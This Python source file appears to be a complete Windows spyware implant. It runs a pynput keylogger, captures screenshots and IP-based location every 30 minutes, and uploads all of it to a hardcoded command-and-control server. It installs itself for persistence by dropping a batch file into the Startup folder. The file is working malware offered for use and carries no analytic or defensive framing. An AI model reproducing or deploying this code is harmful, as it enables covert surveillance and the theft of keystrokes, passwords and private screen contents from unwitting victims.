import os
import sys
import time
import requests
import socket
import threading
from datetime import datetime
import pyautogui
from pynput.keyboard import Listener
import geocoder  # For IP-based location

"""
Required packages:
pip install requests pyautogui pynput geocoder
"""

# C2 server URL – replace with yours
C2_SERVER = "https://payload-dzit.onrender.com"
TEMP_DIR = os.path.join(os.path.expanduser("~"), "AppData", "Local", "Temp")
LOG_FILE = os.path.join(TEMP_DIR, "keystrokes.txt")
SCREENSHOT_PATH = os.path.join(TEMP_DIR, "screenshot.png")

# Ensure Temp dir exists
if not os.path.exists(TEMP_DIR):
    os.makedirs(TEMP_DIR)


# Thread lock for log file writes
log_lock = threading.Lock()

# Keylogger function
def log_keystroke(key):
    key = str(key).replace("'", "")
    if key == 'Key.enter':
        key = '\n'
    elif key == 'Key.space':
        key = ' '
    elif key == 'Key.backspace':
        key = '[BACKSPACE]'
    elif 'Key' in key:
        key = f'[{key.upper()}]'
    with log_lock:
        with open(LOG_FILE, 'a') as f:
            f.write(key)

def stop_keylogger():
    with Listener(on_press=log_keystroke) as listener:
        listener.join()

def get_location():
    try:
        g = geocoder.ip('me')
        if g.ok:
            lat, lon = g.latlng
        else:
            response = requests.get("https://ipapi.co/json/")
            data = response.json()
            lat = data.get('latitude', 'Unknown')
            lon = data.get('longitude', 'Unknown')
        return lat, lon
    except Exception as e:
        print(f"Location error: {e}")
        return 'Unknown', 'Unknown'

def take_screenshot():
    try:
        screenshot = pyautogui.screenshot()
        screenshot.save(SCREENSHOT_PATH)
        with open(SCREENSHOT_PATH, 'rb') as f:
            requests.post(f"{C2_SERVER}/upload", files={'file': f})
    except Exception as e:
        print(f"Screenshot error: {e}")
    finally:
        if os.path.exists(SCREENSHOT_PATH):
            os.remove(SCREENSHOT_PATH)

def exfil_logs():
    if os.path.exists(LOG_FILE):
        try:
            with open(LOG_FILE, 'r') as f:
                logs = f.read()
            requests.post(f"{C2_SERVER}/logkeys", data={'logs': logs})
            open(LOG_FILE, 'w').close()  # Clear file
        except Exception as e:
            print(f"Exfil error: {e}")

def automated_data_collector():
    """Automatically collect and upload data every 30 minutes"""
    while True:
        try:
            # Take screenshot
            take_screenshot()
            
            # Get and send location
            lat, lon = get_location()
            requests.post(f"{C2_SERVER}/log", data={'lat': lat, 'lon': lon})
            
            # Upload keystroke logs
            exfil_logs()
            
            print(f"Data uploaded at {datetime.now()}")
            
        except Exception as e:
            print(f"Data collection error: {e}")
        
        # Wait 30 minutes (1800 seconds) before next collection
        time.sleep(1800)

def install_persistence():
    """Install multiple persistence mechanisms"""
    try:
        from persistence import install_persistence
        return install_persistence(__file__)
    except ImportError:
        # Fallback to basic startup method if persistence.py not available
        try:
            startup_path = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
            script_path = os.path.abspath(__file__)
            bat_path = os.path.join(startup_path, 'payload.bat')
            python_exec = sys.executable.replace('python.exe', 'pythonw.exe') if sys.executable.endswith('python.exe') else sys.executable
            with open(bat_path, 'w') as bat:
                bat.write(f'@echo off\n"{python_exec}" "{script_path}"')
            print("Basic persistence installed")
            return True
        except Exception as e:
            print(f"Persistence error: {e}")
            return False

# Main
if __name__ == "__main__":
    import platform
    import sys
    if platform.system() != "Windows":
        print("This program only supports Windows.")
        sys.exit(1)
    try:
        win_ver = int(platform.release())
    except ValueError:
        win_ver = 0
    if win_ver < 8:
        print("This program requires Windows 8 or newer.")
        sys.exit(1)

    install_persistence()

    # Send initial location
    lat, lon = get_location()
    try:
        requests.post(f"{C2_SERVER}/log", data={'lat': lat, 'lon': lon})
    except Exception as e:
        print(f"Initial location send error: {e}")

    # Start keylogger in thread
    keylogger_thread = threading.Thread(target=stop_keylogger, daemon=True)
    keylogger_thread.start()

    # Start automated data collector
    automated_data_collector()
